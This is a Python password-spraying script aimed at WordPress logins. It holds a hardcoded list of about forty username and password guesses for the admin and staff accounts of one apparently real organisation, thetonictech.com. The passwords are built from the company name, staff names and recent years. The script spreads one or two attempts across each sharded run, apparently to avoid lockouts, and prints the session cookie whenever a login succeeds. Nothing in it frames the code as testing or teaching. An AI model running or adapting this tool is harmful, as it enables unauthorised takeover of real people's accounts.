#!/usr/bin/env python3
# Focused high-value admin/staff WP spray (reuses wp_spray helpers)
import sys, hashlib
try:
    import wp_spray as W
except Exception:
    import importlib.util
    spec=importlib.util.spec_from_file_location("wp_spray","wp_spray.py"); W=importlib.util.module_from_spec(spec); spec.loader.exec_module(W)
TAG="WPFOCUS"
FOCUS = [
 ("thetonictech","Cardtonic@2026"),
 ("thetonictech","Tonictech@2026"),
 ("thetonictech","Cardtonic2024!"),
 ("thetonictech","Admin@2026"),
 ("thetonictech","Odogwu@2025"),
 ("thetonictech","Odogwu@2026"),
 ("thetonictech","Odogwu@2026!"),
 ("thetonictech","TheTonicTech@2025"),
 ("thetonictech","TheTonicTech@2026"),
 ("thetonictech","Tonictech@2024"),
 ("thetonictech","thetonictech@2025"),
 ("thetonictech","Cardtonic.#1"),
 ("thetonictech","Password1#"),
 ("thetonictech","Odogwu@2024"),
 ("thetonictech","Thetonictech@2024"),
 ("thetonictech","Odogwu@2023"),
 ("thetonictech","Tonictech@2023"),
 ("thetonictech","Admin@123"),
 ("thetonictech","Password@123"),
 ("thetonictech","Cardtonic@123"),
 ("admin@thetonictech.com","Admin@2026"),
 ("admin@thetonictech.com","admin@2026"),
 ("admin@thetonictech.com","Password@123"),
 ("admin@thetonictech.com","Cardtonic@2024"),
 ("admin@thetonictech.com","Cardtonic@2025"),
 ("admin@thetonictech.com","TheTonicTech@123"),
 ("thetonictech@thetonictech.com","Cardtonic@2024"),
 ("thetonictech@thetonictech.com","Cardtonic@2025"),
 ("thetonictech@thetonictech.com","Tonictech@2026"),
 ("thetonictech@thetonictech.com","TheTonicTech@123"),
 ("emmanuel@thetonictech.com","Cardtonic@2024"),
 ("emmanuel@thetonictech.com","TheTonicTech@123"),
 ("ann@thetonictech.com","Cardtonic@2024"),
 ("ann@thetonictech.com","TheTonicTech@123"),
 ("samuel@thetonictech.com","samuel@2026!"),
 ("samuel@thetonictech.com","Cardtonic@2024"),
 ("adeniyi@thetonictech.com","Adeniyi@2026!"),
 ("adeniyi@thetonictech.com","Cardtonic@2024"),
 ("glory@thetonictech.com","Glory@2026!"),
 ("david@thetonictech.com","David@2024"),
]
def main():
    shard=int(sys.argv[1]); total=int(sys.argv[2])
    op,cj=W.new_session()
    pair=FOCUS[(shard-1)%len(FOCUS)]
    print(f"{TAG} START args={sys.argv[1:]} focus_n={len(FOCUS)} pair={pair[0]}/{hashlib.sha1(pair[1].encode()).hexdigest()[:10]}",flush=True)
    st,code,sc,extra,html=W.attempt(op,pair[0],pair[1],None)
    print(f"{TAG} ATTEMPT user={pair[0]} pwdh={hashlib.sha1(pair[1].encode()).hexdigest()[:10]} status={st} code={code} extra={str(extra)[:120]}",flush=True)
    if st=='SUCCESS':
        print(f"{TAG} HIT user={pair[0]} pwdh={hashlib.sha1(pair[1].encode()).hexdigest()[:10]} cookie={sc}",flush=True); return
    # if IP is usable, try the next-round pair (use 2nd attempt budget)
    if st in ('FAIL',):
        pair2=FOCUS[(shard-1+len(FOCUS))%len(FOCUS)]
        st2,code2,sc2,extra2,html2=W.attempt(op,pair2[0],pair2[1],W.parse_form(html) if html else None)
        print(f"{TAG} ATTEMPT user={pair2[0]} pwdh={hashlib.sha1(pair2[1].encode()).hexdigest()[:10]} status={st2} code={code2} extra={str(extra2)[:120]}",flush=True)
        if st2=='SUCCESS':
            print(f"{TAG} HIT user={pair2[0]} pwdh={hashlib.sha1(pair2[1].encode()).hexdigest()[:10]} cookie={sc2}",flush=True)
if __name__=="__main__":
    main()
